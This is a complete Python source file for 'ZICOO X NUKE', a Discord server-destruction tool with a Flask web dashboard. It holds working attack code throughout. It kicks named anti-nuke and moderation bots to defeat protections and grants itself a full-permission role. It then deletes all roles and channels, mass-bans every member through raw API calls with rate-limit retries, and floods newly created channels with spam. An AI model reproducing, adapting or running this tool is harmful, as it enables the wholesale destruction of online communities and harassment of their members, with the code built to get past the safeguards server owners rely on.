#!/usr/bin/env python3
# -*- coding: utf-8 -*-

# --------------------------------------------------------------
#  ZICOO X NUKE – FULL FIXED (ban_all raw HTTP member fetch)
# --------------------------------------------------------------

import discord
from discord.ext import commands
import asyncio
import aiohttp
import json
import os
from flask import Flask, render_template, request, jsonify
import threading
import random

# --------------------------------------------------------------
#  Configuration & Globals
# --------------------------------------------------------------
CONFIG_FILE = 'Zico_config.json'
FLASK_HOST = '127.0.0.1'
FLASK_PORT = 5000

app = Flask(__name__, template_folder='templates')

operation_state = {
    "bot_token": "",
    "guild_id": "",
    "operation_active": False,
    "operation_step": "waiting for token",
    "total_messages_sent": 0,
    "total_members_kicked": 0,
    "total_roles_stripped": 0,
    "total_channels_deleted": 0,
    "total_channels_created": 0,
    "bot_online": False,
    "bypass_enabled": True,
    "error_log": "",
    "channel_count": 50,
    "spam_count": 1000,
    "spam_message": "NUKED BY Zicoo",
    "bot_id": "",
    "invite_link": "",
    "join_message": "",
    "console_log": [],
    "stop_requested": False
}

def console_log(msg):
    """Append timestamped message to console log, keep last 200 lines."""
    import datetime
    ts = datetime.datetime.now().strftime("%H:%M:%S")
    entry = f"[{ts}] {msg}"
    print(entry)
    operation_state["console_log"].append(entry)
    if len(operation_state["console_log"]) > 200:
        operation_state["console_log"] = operation_state["console_log"][-200:]

bot = None
bot_loop = None
bot_thread = None

# --------------------------------------------------------------
#  Anti-nuke bots
# --------------------------------------------------------------
ANTINUKE_BOTS = {
    855331472069519410: "Wick",
    1089376453433568357: "Carl-bot",
    156106605762055168: "Dyno",
    936929561853843456: "MEE6",
    388170449376604160: "ProBot",
}

# --------------------------------------------------------------
#  Config helpers
# --------------------------------------------------------------
def load_config():
    if os.path.exists(CONFIG_FILE):
        try:
            with open(CONFIG_FILE, 'r', encoding='utf-8') as f:
                return json.load(f)
        except Exception:
            return {}
    return {}

def save_config(config):
    config['bot_online'] = operation_state.get('bot_online', False)
    with open(CONFIG_FILE, 'w', encoding='utf-8') as f:
        json.dump(config, f, indent=2, ensure_ascii=False)

config_data = load_config()
operation_state['bot_token'] = config_data.get('bot_token', '')
operation_state['guild_id'] = config_data.get('guild_id', '')
operation_state['channel_count'] = config_data.get('channel_count', 50)
operation_state['spam_count'] = config_data.get('spam_count', 200)
operation_state['spam_message'] = config_data.get('spam_message', 'NUKED BY Zicoo')

# --------------------------------------------------------------
#  Rate limit handler
# --------------------------------------------------------------
async def handle_rate_limit(exc):
    if isinstance(exc, discord.errors.HTTPException) and exc.status == 429:
        retry = exc.retry_after
        print(f"[!] Rate-limit hit – sleeping for {retry:.2f}s")
        await asyncio.sleep(retry)
        return True
    return False

# --------------------------------------------------------------
#  Raw HTTP member fetch — bypasses cache entirely
# --------------------------------------------------------------
async def fetch_members_raw(guild_id, token):
    """
    Paginates through /guilds/{id}/members?limit=1000&after={last_id}
    until Discord returns fewer than 1000. Returns list of member dicts.
    """
    # Sanitize token — no whitespace, no newlines
    token = token.strip().replace('\n','').replace('\r','').replace(' ','')
    headers = {
        "Authorization": f"Bot {token}",
        "Content-Type": "application/json"
    }
    members = []
    after   = 0
    connector = aiohttp.TCPConnector(limit=4, force_close=True)
    timeout   = aiohttp.ClientTimeout(total=60)

    try:
        async with aiohttp.ClientSession(connector=connector, timeout=timeout) as session:
            while True:
                url = f"https://discord.com/api/v10/guilds/{guild_id}/members?limit=1000&after={after}"
                while True:
                    async with session.get(url, headers=headers) as r:
                        if r.status == 429:
                            d = await r.json()
                            wait = d.get("retry_after", 1.0)
                            print(f"[!] 429 on member fetch – sleeping {wait:.2f}s")
                            await asyncio.sleep(wait)
                            continue
                        if r.status != 200:
                            body = await r.text()
                            print(f"[!] Member fetch failed {r.status}: {body[:200]}")
                            return members
                        page = await r.json()
                        break

                if not page:
                    break

                members.extend(page)
                print(f"[*] Fetched {len(members)} members so far...")

                if len(page) < 1000:
                    break

                after = int(page[-1]["user"]["id"])
    finally:
        if not connector.closed:
            await connector.close()

    print(f"[+] Total members fetched: {len(members)}")
    return members


# --------------------------------------------------------------
#  Nuke class
# --------------------------------------------------------------
class Nuke:

    @staticmethod
    async def create_top_role(guild):
        print("[*] Ensuring Zicoo Bypass Role…")

        # Always re-fetch guild so role list is fresh
        guild = bot.get_guild(guild.id)
        zicoo_role = discord.utils.get(guild.roles, name="Zicoo")

        if not zicoo_role:
            try:
                zicoo_role = await guild.create_role(
                    name="Zicoo",
                    color=discord.Color.gold(),
                    permissions=discord.Permissions.all()
                )
                print(f"[+] Created immunity role in {guild.name}")
                await asyncio.sleep(1)
            except Exception as e:
                print(f"[!] Error creating role: {e}")
                return None

        # Target = highest position we're allowed to set
        # Discord won't let the bot set a role above its own current top role,
        # so we try descending positions until one sticks.
        target_pos = len(guild.roles) - 1
        moved = False
        for attempt_pos in range(target_pos, 0, -1):
            try:
                await guild.edit_role_positions(positions={zicoo_role: attempt_pos})
                await asyncio.sleep(0.5)
                # Re-fetch to verify
                guild = bot.get_guild(guild.id)
                zicoo_role = discord.utils.get(guild.roles, name="Zicoo")
                if zicoo_role and zicoo_role.position > 1:
                    print(f"[+] Zicoo role at position {zicoo_role.position}")
                    moved = True
                    break
            except Exception as e:
                print(f"[!] Position {attempt_pos} failed: {e}")
                continue

        if not moved:
            print("[!] Could not raise role — bot may lack Manage Roles")

        # Assign role to bot
        try:
            guild = bot.get_guild(guild.id)
            me = guild.me
            if zicoo_role and zicoo_role not in me.roles:
                await me.add_roles(zicoo_role)
                await asyncio.sleep(0.5)
                print("[+] Immunity granted to bot")
        except Exception as e:
            print(f"[!] Error assigning role to bot: {e}")

        return zicoo_role

    @staticmethod
    async def kick_antinuke_bots(guild):
        if not operation_state.get('bypass_enabled'):
            return 0
        print("[*] Kicking Antinuke Bots…")
        targets = []

        for member in guild.members:
            if not member.bot or member == bot.user:
                continue
            if member.id in ANTINUKE_BOTS:
                targets.append(member)
                continue
            if any(kw in member.name.lower() for kw in ["anti", "security", "guard", "protect"]):
                targets.append(member)

        tasks = []
        for member in targets:
            try:
                if guild.me.top_role.position > member.top_role.position:
                    tasks.append(member.kick(reason="Zicoo Nuke Bypass"))
            except Exception as e:
                print(f"[!] Failed to queue kick {member}: {e}")

        kicked = 0
        if tasks:
            results = await asyncio.gather(*tasks, return_exceptions=True)
            kicked = sum(1 for r in results if not isinstance(r, Exception))

        operation_state["total_members_kicked"] += kicked
        print(f"[+] Kicked {kicked} antinuke bots")
        return kicked

    @staticmethod
    async def delete_all_roles(guild):
        await Nuke.create_top_role(guild)
        roles_to_delete = [
            r for r in guild.roles
            if not r.is_default() and not r.managed and r.name != "Zicoo"
            and r.position < guild.me.top_role.position
        ]
        count = 0
        for role in roles_to_delete:
            try:
                await role.delete()
                count += 1
            except Exception as e:
                if await handle_rate_limit(e):
                    continue
                print(f"[!] Failed to delete role {role}: {e}")

        operation_state["total_roles_stripped"] += count
        print(f"[+] Deleted {count} roles")
        return count

    @staticmethod
    async def ban_all_members(guild):
        """
        Fetches ALL members via raw paginated HTTP (bypasses cache),
        then bans concurrently with per-request 429 retry.
        """
        token = operation_state.get('bot_token', '')
        if not token:
            print("[!] No token in operation_state")
            return 0

        if not guild.me.guild_permissions.ban_members:
            print("[!] Bot missing Ban Members permission – aborting.")
            return 0

        raw_members = await fetch_members_raw(guild.id, token)

        if not raw_members:
            print("[!] No members returned from raw fetch.")
            return 0

        bot_id = bot.user.id
        owner_id = guild.owner_id

        # Build target id list — exclude bots, owner, and self
        # Force role refresh after create_top_role
        guild = bot.get_guild(guild.id)
        bot_role_pos = guild.me.top_role.position
        print(f"[DEBUG] bot_top_role after refresh: {bot_role_pos}")

        member_cache = {m.id: m for m in guild.members}

        target_ids = []
        for m_data in raw_members:
            user = m_data.get("user", {})
            uid = int(user.get("id", 0))
            is_bot = user.get("bot", False)

            if uid == bot_id or uid == owner_id:
                continue

            target_ids.append(uid)

        print(f"[*] Banning {len(target_ids)} members concurrently...")

        token = token.strip().replace('\n','').replace('\r','').replace(' ','')
        headers = {
            "Authorization": f"Bot {token}",
            "Content-Type": "application/json"
        }

        connector = aiohttp.TCPConnector(limit=16, force_close=True)
        timeout   = aiohttp.ClientTimeout(total=120)
        count     = 0

        async def ban_one(session, member_id):
            nonlocal count
            url     = f"https://discord.com/api/v10/guilds/{guild.id}/bans/{member_id}"
            payload = {"delete_message_days": 7, "reason": "NUKE"}
            while True:
                try:
                    async with session.put(url, headers=headers, json=payload) as r:
                        if r.status in (200, 204):
                            count += 1
                        elif r.status == 429:
                            d    = await r.json()
                            wait = d.get("retry_after", 1.0)
                            print(f"[!] 429 – sleeping {wait:.2f}s")
                            await asyncio.sleep(wait)
                            continue
                        elif r.status == 403:
                            body = await r.text()
                            print(f"[!] 403 on {member_id}: {body[:120]}")
                        break
                except Exception as e:
                    print(f"[!] ban_one error {member_id}: {e}")
                    break

        try:
            async with aiohttp.ClientSession(connector=connector, timeout=timeout) as session:
                await asyncio.gather(
                    *[ban_one(session, uid) for uid in target_ids],
                    return_exceptions=True
                )
        finally:
            if not connector.closed:
                await connector.close()

        operation_state["total_members_kicked"] += count
        print(f"[+] Banned {count}/{len(target_ids)} members")
        return count

    @staticmethod
    async def kick_all_members(guild):
        token = operation_state.get('bot_token', '')
        await Nuke.create_top_role(guild)
        await asyncio.sleep(2)
        await guild.me.guild_permissions  # force refresh
        bot_role_pos = guild.me.top_role.position
        raw_members = await fetch_members_raw(guild.id, token)
        bot_id = bot.user.id
        owner_id = guild.owner_id
        bot_role_pos = guild.me.top_role.position
        member_cache = {m.id: m for m in guild.members}

        targets = []
        for m_data in raw_members:
            user = m_data.get("user", {})
            uid = int(user.get("id", 0))
            if user.get("bot", False) or uid == owner_id or uid == bot_id:
                continue
            cached = member_cache.get(uid)
            if cached and cached.top_role.position >= bot_role_pos:
                continue
            targets.append(uid)

        count = 0
        headers = {
            "Authorization": f"Bot {token}",
            "Content-Type": "application/json"
        }
        connector = aiohttp.TCPConnector(limit=16, force_close=True)
        timeout = aiohttp.ClientTimeout(total=120)

        async def kick_one(session, uid):
            nonlocal count
            url = f"https://discord.com/api/v10/guilds/{guild.id}/members/{uid}"
            while True:
                try:
                    async with session.delete(url, headers=headers) as r:
                        if r.status in (200, 204):
                            count += 1
                        elif r.status == 429:
                            data = await r.json()
                            wait = data.get("retry_after", 1.0)
                            await asyncio.sleep(wait)
                            continue
                        break
                except Exception as e:
                    print(f"[!] kick_one error {uid}: {e}")
                    break

        async with aiohttp.ClientSession(connector=connector, timeout=timeout) as session:
            await asyncio.gather(*[kick_one(session, uid) for uid in targets], return_exceptions=True)

        operation_state["total_members_kicked"] += count
        print(f"[+] Kicked {count}/{len(targets)} members")
        return count

    @staticmethod
    async def delete_all_channels(guild):
        await Nuke.create_top_role(guild)
        # Re-fetch guild to get fresh channel list
        guild = bot.get_guild(guild.id)
        # Delete text/voice/stage first, then categories
        non_cats = [ch for ch in guild.channels if not isinstance(ch, discord.CategoryChannel)]
        cats     = [ch for ch in guild.channels if isinstance(ch, discord.CategoryChannel)]
        count = 0
        for channel in non_cats + cats:
            while True:
                try:
                    await channel.delete()
                    count += 1
                    break
                except discord.errors.HTTPException as e:
                    if e.status == 429:
                        await asyncio.sleep(e.retry_after)
                        continue
                    print(f"[!] Failed to delete {channel}: {e}")
                    break
                except Exception as e:
                    print(f"[!] Failed to delete {channel}: {e}")
                    break

        operation_state["total_channels_deleted"] += count
        print(f"[+] Deleted {count} channels")
        return count

    @staticmethod
    async def create_channels(guild, config):
        count = config.get("channel_count", 50)
        ch_name = config.get("channel_name", "nuked")
        EMOJIS = ["⚡", "💀", "🔥", "💣", "👁️", "⚠️", "☠️", "💥", "🗡️"]

        created_channels = []

        async def create_ch(name):
            while True:
                try:
                    ch = await guild.create_text_channel(name)
                    return ch
                except discord.errors.HTTPException as e:
                    if e.status == 429:
                        await asyncio.sleep(e.retry_after)
                        continue
                    return None
                except Exception:
                    return None

        # Batch in groups of 10 to avoid hammering rate limits
        batch_size = 10
        names = [f"{ch_name}-{EMOJIS[i % len(EMOJIS)]}-{i}" for i in range(count)]
        for i in range(0, len(names), batch_size):
            batch = names[i:i+batch_size]
            results = await asyncio.gather(*[create_ch(n) for n in batch], return_exceptions=True)
            for r in results:
                if isinstance(r, discord.TextChannel):
                    created_channels.append(r)
            await asyncio.sleep(0.3)

        operation_state["total_channels_created"] += len(created_channels)
        print(f"[+] Created {len(created_channels)} channels")
        # Return the actual channel objects — spam uses these directly
        return created_channels

    @staticmethod
    async def spam_channels(channels, config):
        """
        Spam via raw HTTP using channel IDs — avoids stale discord.py cache 404s.
        channels: list of discord.TextChannel objects OR channel IDs (int).
        """
        spam_count = config.get("spam_count", 1000)
        spam_msg   = config.get("spam_message", "NUKED BY Zicoo")
        token      = operation_state.get("bot_token", "").strip().replace('\n','').replace('\r','').replace(' ','')
        sent       = 0

        headers = {
            "Authorization": f"Bot {token}",
            "Content-Type": "application/json"
        }

        # Normalise to IDs
        channel_ids = []
        for ch in channels:
            if isinstance(ch, int):
                channel_ids.append(ch)
            elif hasattr(ch, "id"):
                channel_ids.append(ch.id)

        connector = aiohttp.TCPConnector(limit=20, force_close=True)
        timeout   = aiohttp.ClientTimeout(total=300)

        async def send_one(session, ch_id, msg):
            nonlocal sent
            url = f"https://discord.com/api/v10/channels/{ch_id}/messages"
            while True:
                try:
                    async with session.post(url, headers=headers, json={"content": msg}) as r:
                        if r.status in (200, 201):
                            sent += 1
                            return
                        elif r.status == 429:
                            data = await r.json()
                            wait = data.get("retry_after", 1.0)
                            await asyncio.sleep(wait)
                            continue
                        elif r.status == 404:
                            print(f"[!] Channel {ch_id} not found (404) – skipping")
                            return
                        else:
                            body = await r.text()
                            print(f"[!] Spam {ch_id} -> {r.status}: {body[:80]}")
                            return
                except Exception as e:
                    print(f"[!] send_one error {ch_id}: {e}")
                    return

        per_ch = max(1, min(spam_count, 500))
        try:
            async with aiohttp.ClientSession(connector=connector, timeout=timeout) as session:
                tasks = []
                for ch_id in channel_ids:
                    for _ in range(per_ch):
                        tasks.append(send_one(session, ch_id, spam_msg))

                batch_size = 30
                for i in range(0, len(tasks), batch_size):
                    if operation_state.get("stop_requested", False):
                        print("[!] Spam stopped by user")
                        break
                    await asyncio.gather(*tasks[i:i+batch_size], return_exceptions=True)
                    await asyncio.sleep(0.05)
                    if sent > 0 and sent % 100 == 0:
                        print(f"[*] Spam progress: {sent} sent so far...")
        finally:
            if not connector.closed:
                await connector.close()

        operation_state["total_messages_sent"] += sent
        print(f"[+] Sent {sent} messages")
        return sent


# --------------------------------------------------------------
#  Core nuke orchestration
# --------------------------------------------------------------
async def execute_nuke(guild, config):
    operation_state['operation_active'] = True
    operation_state['stop_requested'] = False
    operation_state['operation_step'] = "starting nuke"
    console_log("⚡ NUKE STARTED")
    try:
        if operation_state.get('bypass_enabled'):
            console_log("🔍 Kicking antinuke bots...")
            kicked = await Nuke.kick_antinuke_bots(guild)
            console_log(f"✓ Kicked {kicked} antinuke bots")

        await Nuke.create_top_role(guild)
        console_log("✓ Immunity role created")

        new_name = config.get('server_name', '[DESTROYED] BY ZICOO')
        try:
            await guild.edit(name=new_name)
            operation_state['operation_step'] = f"renamed → {new_name}"
            console_log(f"✓ Server renamed → {new_name}")
        except Exception as e:
            console_log(f"✗ Rename failed: {e}")

        console_log("🗑 Deleting roles...")
        rc = await Nuke.delete_all_roles(guild)
        console_log(f"✓ Deleted {rc} roles")

        console_log("🔨 Banning all members...")
        bc = await Nuke.ban_all_members(guild)
        console_log(f"✓ Banned {bc} members")

        console_log("💣 Deleting all channels...")
        dc = await Nuke.delete_all_channels(guild)
        console_log(f"✓ Deleted {dc} channels")

        console_log(f"📢 Creating {config.get('channel_count', 50)} channels...")
        new_channels = await Nuke.create_channels(guild, config)
        console_log(f"✓ Created {len(new_channels)} channels")

        if new_channels:
            console_log(f"📨 Spamming {len(new_channels)} channels...")
            sc = await Nuke.spam_channels(new_channels, config)
            console_log(f"✓ Sent {sc} messages")

        operation_state['operation_step'] = "complete"
        console_log("💀 NUKE COMPLETE")
    except Exception as e:
        operation_state['error_log'] = str(e)
        console_log(f"✗ Nuke error: {e}")
    finally:
        operation_state['operation_active'] = False


# --------------------------------------------------------------
#  Async bridge for Flask thread
# --------------------------------------------------------------
def run_async(coro):
    if bot_loop and bot_loop.is_running():
        return asyncio.run_coroutine_threadsafe(coro, bot_loop)
    else:
        print("[!] Bot loop not running")
        return None


# --------------------------------------------------------------
#  Bot start / restart
# --------------------------------------------------------------
def sanitize_token(token: str) -> str:
    """Strip every kind of whitespace, BOM, zero-width chars, and control chars."""
    import unicodedata
    # Remove BOM
    token = token.replace('\ufeff', '')
    # Remove all whitespace variants
    token = token.strip()
    # Remove control characters and zero-width Unicode chars
    cleaned = []
    for ch in token:
        cat = unicodedata.category(ch)
        # Keep only printable non-space characters
        if cat.startswith('C') or cat == 'Zs':
            continue
        cleaned.append(ch)
    return ''.join(cleaned)


def start_bot(token):
    token = sanitize_token(token)
    print(f"[*] Starting bot thread... (token length: {len(token)})")
    # Hard guard — Discord tokens are always 70-100 chars
    if len(token) < 50 or len(token) > 120:
        operation_state['error_log'] = f"Token length {len(token)} looks wrong — check for extra characters"
        print(f"[!] Suspicious token length: {len(token)}")
        operation_state['bot_online'] = False
        return
    try:
        global bot_loop, bot

        intents = discord.Intents.all()
        bot = commands.Bot(command_prefix="!", intents=intents)

        @bot.event
        async def on_ready():
            print(f"[+] Bot online: {bot.user} (ID: {bot.user.id})")
            for g in bot.guilds:
                print(f"    {g.name} | ID: {g.id}")
            operation_state['bot_online'] = True
            operation_state['bot_id'] = str(bot.user.id)

            if operation_state.get('guild_id'):
                try:
                    gid = int(operation_state['guild_id'])
                    g = bot.get_guild(gid)
                    if g:
                        await Nuke.create_top_role(g)
                    else:
                        print(f"[!] Guild {gid} not found")
                        operation_state['error_log'] = f"Guild {gid} not found."
                except Exception as e:
                    print(f"[!] Guild init error: {e}")

        @bot.event
        async def on_error(event, *args, **kwargs):
            print(f"[!] Discord Error: {event}")

        bot_loop = asyncio.new_event_loop()
        asyncio.set_event_loop(bot_loop)
        bot_loop.run_until_complete(bot.start(token))

    except discord.LoginFailure as e:
        print(f"[!] LoginFailure: {e}")
        operation_state['error_log'] = f"Invalid token: {str(e)}"
        operation_state['bot_online'] = False
    except RuntimeError as e:
        operation_state['error_log'] = str(e)
        operation_state['bot_online'] = False
    except Exception as e:
        print(f"[!] Exception: {type(e).__name__}: {e}")
        operation_state['error_log'] = str(e)
        operation_state['bot_online'] = False


def init_bot(token):
    global bot_thread, bot_loop

    token = sanitize_token(token)
    print(f"[*] init_bot — sanitized token length: {len(token)}")

    if bot_thread and bot_thread.is_alive():
        try:
            if bot_loop:
                bot_loop.call_soon_threadsafe(bot_loop.stop)
            bot_thread.join(timeout=2)
        except Exception as e:
            print(f"[!] Error killing thread: {e}")

    operation_state['bot_online'] = False
    operation_state['error_log'] = ""

    if not token or len(token) < 50:
        operation_state['error_log'] = f"Token too short ({len(token)} chars) — paste the full token"
        return False

    # Store the clean token
    operation_state['bot_token'] = token

    bot_thread = threading.Thread(target=start_bot, args=(token,), daemon=True)
    bot_thread.start()
    return True


# --------------------------------------------------------------
#  Flask routes
# --------------------------------------------------------------
@app.route('/')
def index():
    return render_template('dashboard.html')

@app.route('/api/state', methods=['POST'])
def set_state():
    data = request.json
    if 'bot_token' in data:
        token = sanitize_token(str(data['bot_token']))
        print(f"[*] /api/state received token length: {len(token)}")
        if token and len(token) >= 50:
            init_bot(token)
            return jsonify({'success': True, 'connecting': True})
        else:
            return jsonify({'error': f'Token too short ({len(token)} chars)'}), 400
    if 'guild_id' in data:
        guild_id = data['guild_id'].strip()
        if guild_id:
            operation_state['guild_id'] = guild_id
    save_config({
        'bot_token': operation_state.get('bot_token', ''),
        'guild_id': operation_state.get('guild_id', ''),
        'channel_count': operation_state['channel_count'],
        'spam_count': operation_state['spam_count'],
        'spam_message': operation_state['spam_message']
    })
    return jsonify({'success': True, 'bot_online': operation_state['bot_online']})

@app.route('/api/status', methods=['GET'])
def get_status():
    return jsonify({
        'bot_online': operation_state['bot_online'],
        'operation_active': operation_state['operation_active'],
        'operation_step': operation_state['operation_step'],
        'total_messages_sent': operation_state['total_messages_sent'],
        'total_members_kicked': operation_state['total_members_kicked'],
        'total_roles_stripped': operation_state['total_roles_stripped'],
        'total_channels_deleted': operation_state['total_channels_deleted'],
        'total_channels_created': operation_state['total_channels_created'],
        'error_log': operation_state['error_log'],
        'channel_count': operation_state['channel_count'],
        'spam_count': operation_state['spam_count'],
        'spam_message': operation_state['spam_message'],
        'bot_id': operation_state['bot_id'],
        'bypass_enabled': operation_state.get('bypass_enabled', False)
    })

@app.route('/api/user', methods=['POST'])
def get_user():
    if not bot or not bot.user:
        return jsonify({'success': False, 'error': 'Bot not connected'})
    avatar_url = bot.user.avatar.url if bot.user.avatar else None
    return jsonify({
        'success': True,
        'user': {
            'username': bot.user.name,
            'discriminator': str(bot.user.discriminator),
            'id': str(bot.user.id),
            'avatar': avatar_url
        }
    })

@app.route('/api/config', methods=['POST'])
def save_config_endpoint():
    data = request.json
    operation_state['channel_count'] = int(data.get('channel_count', 15))
    operation_state['spam_count'] = int(data.get('spam_count', 200))
    operation_state['spam_message'] = data.get('spam_message', 'NUKED BY Zicoo')
    save_config({
        'bot_token': operation_state.get('bot_token', ''),
        'guild_id': operation_state.get('guild_id', ''),
        'channel_count': operation_state['channel_count'],
        'spam_count': operation_state['spam_count'],
        'spam_message': operation_state['spam_message']
    })
    return jsonify({'success': True})

@app.route('/api/bypass', methods=['POST'])
def enable_bypass():
    operation_state['bypass_enabled'] = True
    return jsonify({'success': True, 'bypass_enabled': True})

@app.route('/api/execute', methods=['POST'])
def execute():
    if not bot or not bot.user:
        return jsonify({'error': 'Bot not initialized'}), 400
    if not operation_state.get('bot_online'):
        return jsonify({'error': 'Bot offline'}), 400
    if not operation_state.get('guild_id'):
        return jsonify({'error': 'Guild ID not set'}), 400

    data = request.json
    action = data.get('action', '')
    guild_id_str = operation_state.get('guild_id', '')

    print(f"[!] /api/execute received action: {action}")

    config = {
        'channel_count': operation_state['channel_count'],
        'spam_count': operation_state['spam_count'],
        'spam_message': operation_state['spam_message'],
        'invite_link': operation_state.get('invite_link', ''),
        'join_message': operation_state.get('join_message', '')
    }
    if 'channel_name' in data:
        config['channel_name'] = data['channel_name']
    if 'server_name' in data:
        config['server_name'] = data['server_name']
    if 'role_name' in data:
        config['role_name'] = data['role_name']

    try:
        guild_id = int(guild_id_str)
        guild = bot.get_guild(guild_id)
        if not guild:
            return jsonify({'error': f'Guild {guild_id} not found'}), 400

        if action == 'ban_all':
            console_log("🔨 Ban All triggered")
            async def _ban():
                c = await Nuke.ban_all_members(guild)
                console_log(f"✓ Banned {c} members")
            run_async(_ban())

        elif action == 'kick_all':
            console_log("👢 Kick All triggered")
            async def _kick():
                c = await Nuke.kick_all_members(guild)
                console_log(f"✓ Kicked {c} members")
            run_async(_kick())

        elif action == 'delete_ch':
            console_log("💣 Delete Channels triggered")
            async def _delch():
                c = await Nuke.delete_all_channels(guild)
                console_log(f"✓ Deleted {c} channels")
            run_async(_delch())

        elif action == 'create_ch':
            console_log(f"📢 Create Channels triggered ({config.get('channel_count')} ch)")
            async def _crch():
                chs = await Nuke.create_channels(guild, config)
                console_log(f"✓ Created {len(chs)} channels")
            run_async(_crch())

        elif action == 'spam':
            channels = [ch for ch in guild.channels if isinstance(ch, discord.TextChannel)]
            console_log(f"📨 Spam triggered on {len(channels)} channels")
            if channels:
                async def _spam():
                    c = await Nuke.spam_channels(channels, config)
                    console_log(f"✓ Sent {c} messages")
                run_async(_spam())

        elif action == 'rename_srv':
            new_name = config.get('server_name', '[DESTROYED]')
            console_log(f"✏️ Rename Server → {new_name}")
            async def do_rename():
                await guild.edit(name=new_name)
                console_log(f"✓ Server renamed → {new_name}")
            run_async(do_rename())

        elif action == 'rename_roles':
            role_name = config.get('role_name', 'Zicoo')
            console_log(f"🏷 Rename Roles → '{role_name}'")
            async def do_rename_roles():
                # Re-fetch guild so role list and positions are fresh
                g = bot.get_guild(guild.id)
                bot_top = g.me.top_role.position
                roles = [
                    r for r in g.roles
                    if not r.is_default()
                    and not r.managed
                    and r.position < bot_top
                ]
                renamed = 0
                failed  = 0
                for role in roles:
                    while True:
                        try:
                            await role.edit(name=role_name)
                            renamed += 1
                            break
                        except discord.errors.HTTPException as e:
                            if e.status == 429:
                                await asyncio.sleep(e.retry_after)
                                continue
                            console_log(f"✗ Could not rename '{role.name}': {e}")
                            failed += 1
                            break
                        except Exception as e:
                            console_log(f"✗ Could not rename '{role.name}': {e}")
                            failed += 1
                            break
                console_log(f"✓ Renamed {renamed} roles → '{role_name}' ({failed} skipped)")
            run_async(do_rename_roles())

        elif action == 'complete_nuke':
            run_async(execute_nuke(guild, config))

        elif action == 'fuck_it':
            console_log("💀 FUCK IT — full sequence initiated")
            run_async(execute_nuke(guild, config))

        elif action == 'stop':
            operation_state['operation_active'] = False
            operation_state['stop_requested'] = True
            console_log("⛔ Operation stopped by user")

        return jsonify({'success': True})

    except ValueError:
        return jsonify({'error': 'Invalid guild ID format'}), 400
    except Exception as e:
        operation_state['error_log'] = str(e)
        return jsonify({'error': str(e)}), 500


# --------------------------------------------------------------
#  Console log route
# --------------------------------------------------------------
@app.route('/api/console', methods=['GET'])
def get_console():
    return jsonify({'logs': operation_state.get('console_log', [])})

@app.route('/api/console/clear', methods=['POST'])
def clear_console():
    operation_state['console_log'] = []
    return jsonify({'success': True})

# --------------------------------------------------------------
#  Server info route
# --------------------------------------------------------------
@app.route('/api/guild/info', methods=['GET'])
def guild_info():
    if not bot or not bot.user:
        return jsonify({'error': 'Bot not connected'}), 400
    gid_str = operation_state.get('guild_id', '')
    if not gid_str:
        return jsonify({'error': 'No guild set'}), 400
    try:
        guild = bot.get_guild(int(gid_str))
        if not guild:
            return jsonify({'error': 'Guild not found'}), 404

        owner = guild.owner
        owner_info = {
            'name': str(owner) if owner else 'Unknown',
            'id': str(guild.owner_id)
        }

        admins = []
        for member in guild.members:
            if member.bot:
                continue
            if member.guild_permissions.administrator and member.id != guild.owner_id:
                admins.append({'name': str(member), 'id': str(member.id)})

        channels = []
        for ch in sorted(guild.channels, key=lambda c: c.position):
            channels.append({
                'name': ch.name,
                'id': str(ch.id),
                'type': str(ch.type).replace('ChannelType.', '')
            })

        members = []
        for m in sorted(guild.members, key=lambda x: x.name.lower()):
            members.append({
                'name': str(m),
                'id': str(m.id),
                'bot': m.bot,
                'admin': m.guild_permissions.administrator
            })

        return jsonify({
            'name': guild.name,
            'id': str(guild.id),
            'member_count': guild.member_count,
            'owner': owner_info,
            'admins': admins,
            'channels': channels,
            'members': members
        })
    except Exception as e:
        return jsonify({'error': str(e)}), 500

# --------------------------------------------------------------
#  Create invite route
# --------------------------------------------------------------
@app.route('/api/guild/invite', methods=['POST'])
def create_invite():
    if not bot or not bot.user:
        return jsonify({'error': 'Bot not connected'}), 400
    gid_str = operation_state.get('guild_id', '')
    if not gid_str:
        return jsonify({'error': 'No guild set'}), 400

    data = request.json or {}
    channel_id = data.get('channel_id')
    max_age = int(data.get('max_age', 86400))   # default 24h
    max_uses = int(data.get('max_uses', 0))      # 0 = unlimited

    async def _make_invite():
        guild = bot.get_guild(int(gid_str))
        if not guild:
            return None
        ch = None
        if channel_id:
            ch = guild.get_channel(int(channel_id))
        if not ch:
            # pick first text channel
            for c in guild.channels:
                if isinstance(c, discord.TextChannel):
                    ch = c
                    break
        if not ch:
            return None
        inv = await ch.create_invite(max_age=max_age, max_uses=max_uses, unique=True)
        console_log(f"🔗 Invite created: {inv.url}")
        return inv.url

    future = run_async(_make_invite())
    if not future:
        return jsonify({'error': 'Bot loop not running'}), 500

    import concurrent.futures
    try:
        url = future.result(timeout=10)
        if url:
            return jsonify({'success': True, 'invite': url})
        return jsonify({'error': 'Could not create invite'}), 500
    except concurrent.futures.TimeoutError:
        return jsonify({'error': 'Timeout creating invite'}), 500
    except Exception as e:
        return jsonify({'error': str(e)}), 500


# --------------------------------------------------------------
#  Entry point
# --------------------------------------------------------------
if __name__ == '__main__':
    print("[+] ZICOO X NUKE - ZICOO EDITION")
    print("[+] Dashboard: http://localhost:5000")

    if not os.path.exists('templates'):
        os.makedirs('templates')

    app.run(debug=False, host=FLASK_HOST, port=FLASK_PORT, threaded=True)